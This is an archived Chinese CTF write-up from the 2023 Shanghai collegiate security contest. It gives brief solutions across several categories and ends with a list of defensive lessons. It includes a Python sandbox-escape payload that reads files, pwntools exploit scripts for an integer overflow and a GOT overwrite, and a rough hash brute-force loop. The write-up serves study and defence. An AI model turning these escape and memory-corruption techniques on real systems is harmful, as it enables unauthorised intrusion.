---
title: 2023 第八届上海市大学生网络安全大赛与磐石行动复盘
author: Ner0p1r
blog_name: Ner0p1r's Blog
blog_url: https://iloli.moe/
source_url: https://iloli.moe/posts/2023-shanghai-collegiate-competition-review
published_at: '2023-10-28'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- Competition
- Record
- Ner0p1r
- IceCliffs
- iloli.moe
summary: 本文为个人技术学习与工程实践笔记，所涉操作仅应在获得授权的环境中进行。因不当使用造成的后果由使用者自行承担。 有线下机会，但未能成行 对流量进行审计 查看全图 发现 openssl 加解密脚本，将其提取出来，用脚本还原 HTTP
  响应中的值即可 查看全图 Flag 查看全图 flag{1ec5be5a-afbd-486...
license: 版权归原作者所有
content_hash: sha256:43562ac012a84079672d5f0370685a870e4433f5109dc07a5e88271938c4a938
---

> **原文标题**：2023 第八届上海市大学生网络安全大赛与磐石行动复盘
> **作者 / 博客**：Ner0p1r（[Ner0p1r's Blog](https://iloli.moe/)）
> **原文链接**：<https://iloli.moe/posts/2023-shanghai-collegiate-competition-review>
> **发布日期**：2023-10-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

免责声明

本文为个人技术学习与工程实践笔记，所涉操作仅应在获得授权的环境中进行。因不当使用造成的后果由使用者自行承担。

有线下机会，但未能成行

## Misc

### complicated_http

对流量进行审计

![img](https://bfs.iloli.moe/images/2023shdxs/80b71666-3b6e-4d29-8aaf-393c6131552a.png)

查看全图

发现 openssl 加解密脚本，将其提取出来，用脚本还原 HTTP 响应中的值即可

```bash
<?php
$data = 'U0JVbEhsQkNRSTRxNXVBWHRvNGFTWkdZSUpxZGdkT2QvekdmVEdaYVJheXNKV0ZkZ1dkbm53UlQ1eDdsL2JBNnBVb1g4cHFKTmdzTml2aXVJNmFuZkdnZFBqTmlQa2wzbDRzZVVjZVFnT2I5OVB3QUQ5Skp3YmlhLzVHSHdSVGE4nhik+HAVznfOIKw3';
$data = base64_decode($data);
$key="9d239b100645bd71";
$magicNum=hexdec(substr($key,0,2))%16;
$data=substr($data,0,strlen($data)-$magicNum);
echo openssl_decrypt(base64_decode($data), "AES-128-ECB", $key,OPENSSL_PKCS1_PADDING);
```

![img](https://bfs.iloli.moe/images/2023shdxs/374bed99-e13d-4e31-94bc-8955478dbb31.png)

查看全图

Flag

![img](https://bfs.iloli.moe/images/2023shdxs/8b6819fc-0e78-4810-ac5c-61dbe8728cf6.png)

查看全图

flag{1ec5be5a-afbd-4867-800b-3eb739b9e3bd}

### goog_http

下载压缩包后修改后缀解压，得到两张图片，推测为盲水印题；使用 bmw 并将 alpha 设为 10.0，还原出 flag.zip 的密码

![img](https://bfs.iloli.moe/images/2023shdxs/e17c4a40-cf56-4d8a-bf8c-62cdb3bad81d.png)

查看全图

```bash
python3 bwmforpy3.py decode one.png theother.png password.png --alpha 10.0
```

![img](https://bfs.iloli.moe/images/2023shdxs/3b63ed0b-c406-481d-8015-b1849959ef2c.png)

查看全图

得到密码为 XD8C2VOKEU 直接解压压缩包获取到 flag

![img](https://bfs.iloli.moe/images/2023shdxs/59c94305-1968-4535-8537-6f7d32e5c8fd.png)

查看全图

flag{d580cc00-e489-467e-882b-1c340560533a}

### 优雅内存

## Reverse

### flag 在哪？

![img](https://bfs.iloli.moe/images/2023shdxs/4d3fb85b-8547-49b9-9fb2-a8f1385cbeee.png)

查看全图

![img](https://bfs.iloli.moe/images/2023shdxs/7d6770e4-50fa-4ad0-93ab-907647bd8f4e.png)

查看全图

两步异或

flag{UUU123QWE}

### ezEXE

rc4

![img](https://bfs.iloli.moe/images/2023shdxs/6c849156-a96c-49fd-a005-7ed8b8b46a89.png)

查看全图

### **encrytor**

Rust 编写的加密程序，通过动态调试即可得到

![img](https://bfs.iloli.moe/images/2023shdxs/50cbe1c1-fc05-43b3-98a9-78c4cea93634.png)

查看全图

![img](https://bfs.iloli.moe/images/2023shdxs/04cb592d-15d2-4855-980f-c6944adc2e9c.png)

查看全图

flag{3df837d045ea07d9230cd23047a}

## Web

### CookieBack

访问页面，提示需要携带 cookie，按照提示设置 cookie 值即可

![img](https://bfs.iloli.moe/images/2023shdxs/faf7cf3d-efb5-447a-8ae0-02262fe57462.png)

查看全图

### Ezpython

Py jail 逃逸，枚举可用的对象与方法即可完成

![img](https://bfs.iloli.moe/images/2023shdxs/fa343412-b099-4fc5-bba5-36d056a395c3.png)

查看全图

最终发现 flag 就位于当前目录下。

```bash
print(().__class__.__bases__[0].__subclasses__()[118].__dict__['get_data'](112, 'flag'))
```

### easy_node

直接访问

![img](https://bfs.iloli.moe/images/2023shdxs/ffd54384-33fa-4b49-b5ef-f8556af445d8.png)

查看全图

访问 /vm2_tester 构造参数返回

![img](https://bfs.iloli.moe/images/2023shdxs/2f2bf2b2-af1c-40d6-b205-ea98fcbf5325.png)

查看全图

![img](https://bfs.iloli.moe/images/2023shdxs/b7af2193-9e17-4570-b4f1-9dcf38af9d84.png)

查看全图

## Crypto

### Biard

![img](https://bfs.iloli.moe/images/2023shdxs/403dbf21-3e93-41d6-b269-612d82f68623.png)

查看全图

打开文档，在每张小鸟的备注中可以看到 char( 字样，逐个解码即可

flag{birdislovely}

### dirty_flag

编码两次，直接进行两轮暴力破解

```bash
alpha = string.digits + string.ascii_lowercase
for a in alpha:
    for b in alpha:
        for c in alpha:
            for d in alpha:
                for e in alpha:
                    for f in alpha:
                        # t1 = f"flag{{09{a}{b}{c}{d}{e}{f}"
                        t1 = f"{a}{b}{c}{d}{e}{f}755ca2}}"
                        print(t1)
                        if (hash(t1) == "145723dad4c351b6fa678a5d83db3a3f08c36101b6542249f88a75f75413d1bd"):
                            print(t1, hash(t1))
                            sys.exit()
                        # t1 = f"LitCTF{{md5can{i}{j}3de{l}rypt213thoughcr{k}sh}}"
                        # t1_hash = hashlib.md5(t1.encode('utf-8')).hexdigest()
                        # if t1_hash == "496603d6953a15846cd7cc476f146771":
                            # print(t1, t1_hash)
                            # sys.exit()
                        # print(f"{t1} -> {t1_hash}")
# alpha = string.digits + string.ascii_lowercase
# for a in alpha:
#     for b in alpha:
#         for c in alpha:
#             for d in alpha:
#                 t1 = f"{a}{b}{c}{d}"
#                 if (hash(t1) == "a64cd974e0dbd6f6a289ebd2080ffb6e8ac47f794e02cde4db2239c42f63b6ba"):
#                     print(t1, hash(t1))
#                     sys.exit()
#                 # t1 = f"LitCTF{{md5can{i}{j}3de{l}rypt213thoughcr{k}sh}}"
#                 # t1_hash = hashlib.md5(t1.encode('utf-8')).hexdigest()
#                 # if t1_hash == "496603d6953a15846cd7cc476f146771":
#                     # print(t1, t1_hash)
#                     # sys.exit()
#                 # print(f"{t1} -> {t1_hash}")
```

### Crackme

题目保留了原始 flag，可直接获得

![img](https://bfs.iloli.moe/images/2023shdxs/1c73cf8b-58a9-4fc0-b4ad-bb89cd1ba5c4.png)

查看全图

### Twice

简单 rsa，给了公私钥

双重 rsa 解密

flag{1a100d2c0dab19c4430e7d73762b3423}

### RSA_like

大模数维纳攻击，变异 rsa 解密

flag{4872c7e4cc11508f8325f6fb68512a23}

## Pwn

### Keybox

利用整型溢出使取值判断失效，将 retaddr 改写为后门函数入口。本地环境因 libc 版本不同出现栈对齐问题，可通过调整 retaddr 起始位置跳过 pop rbp 指令；远程环境并未出现该问题。

```python
from pwn import*
io = process("./pwn")
elf = ELF("./pwn")
libc = ELF("./libc.so.6")
io.recvuntil("Input the first key: ")
buf = -0x7fffffffffffffef
io.sendline(str(buf))
io.recvuntil("Input the second key: ")
io.sendline('4200293')
io.interactive()
```

### Changeaddr

flag 被读入 bss 段，直接利用任意读泄漏即可

```python
from pwn import*
io = process("./pwn")
elf = ELF("./pwn")
io.recvuntil("Now you can write one 4 byte value to memory. Where would you like to write?")
io.sendline(str(hex(elf.got['exit']))[:2])
io.recvuntil("What value would you like to write to ")
io.sendline('804932c')
io.recvuntil("input anything to get the final flag, it should be used to lead to a special segment fault!")
io.sendline('1')
io.recv()
```

## 防御启示

1. **传输层之外不应再暴露可逆加密与密钥**：流量中直接出现 AES 密钥与加解密脚本，说明敏感数据由客户端自行加密且密钥随流量暴露。业务应使用 TLS 承载机密性，密钥由服务端下发或协商，禁止硬编码在脚本与客户端中。
2. **图片等媒体文件需要重编码与隐写检测**：盲水印工具能在视觉无损的前提下写入信息，图片文件尾（IEND 之后）附加数据同样是常见载荷位置。上传审核应重编码文件、剥离附加数据，并对 LSB 平面做统计检测。
3. **语言级沙箱不是安全边界**：本题反复出现 Python 沙箱逃逸与 vm2 沙箱逃逸，根因是把不可信代码放在同一进程内解释执行。不可信代码应放入独立进程或容器，配合 seccomp、只读挂载、网络与权限裁剪，避免只依赖对象属性黑名单。
4. **二进制程序要同时做代码层与编译层加固**：整型溢出使判断失效、任意写原语、栈布局操纵等问题，需要代码层的整数与边界校验，以及编译期的栈保护、PIE/ASLR、RELRO 等缓解措施；对外接口不应开放任意地址读写能力。
5. **RSA 参数须符合安全要求**：题目中出现小私钥指数导致的维纳攻击与双重 RSA，说明参数选择不当会使密钥可被还原。密钥应使用足够长度与密码学安全随机源生成，避免在不同密钥之间复用素数或公共模数。
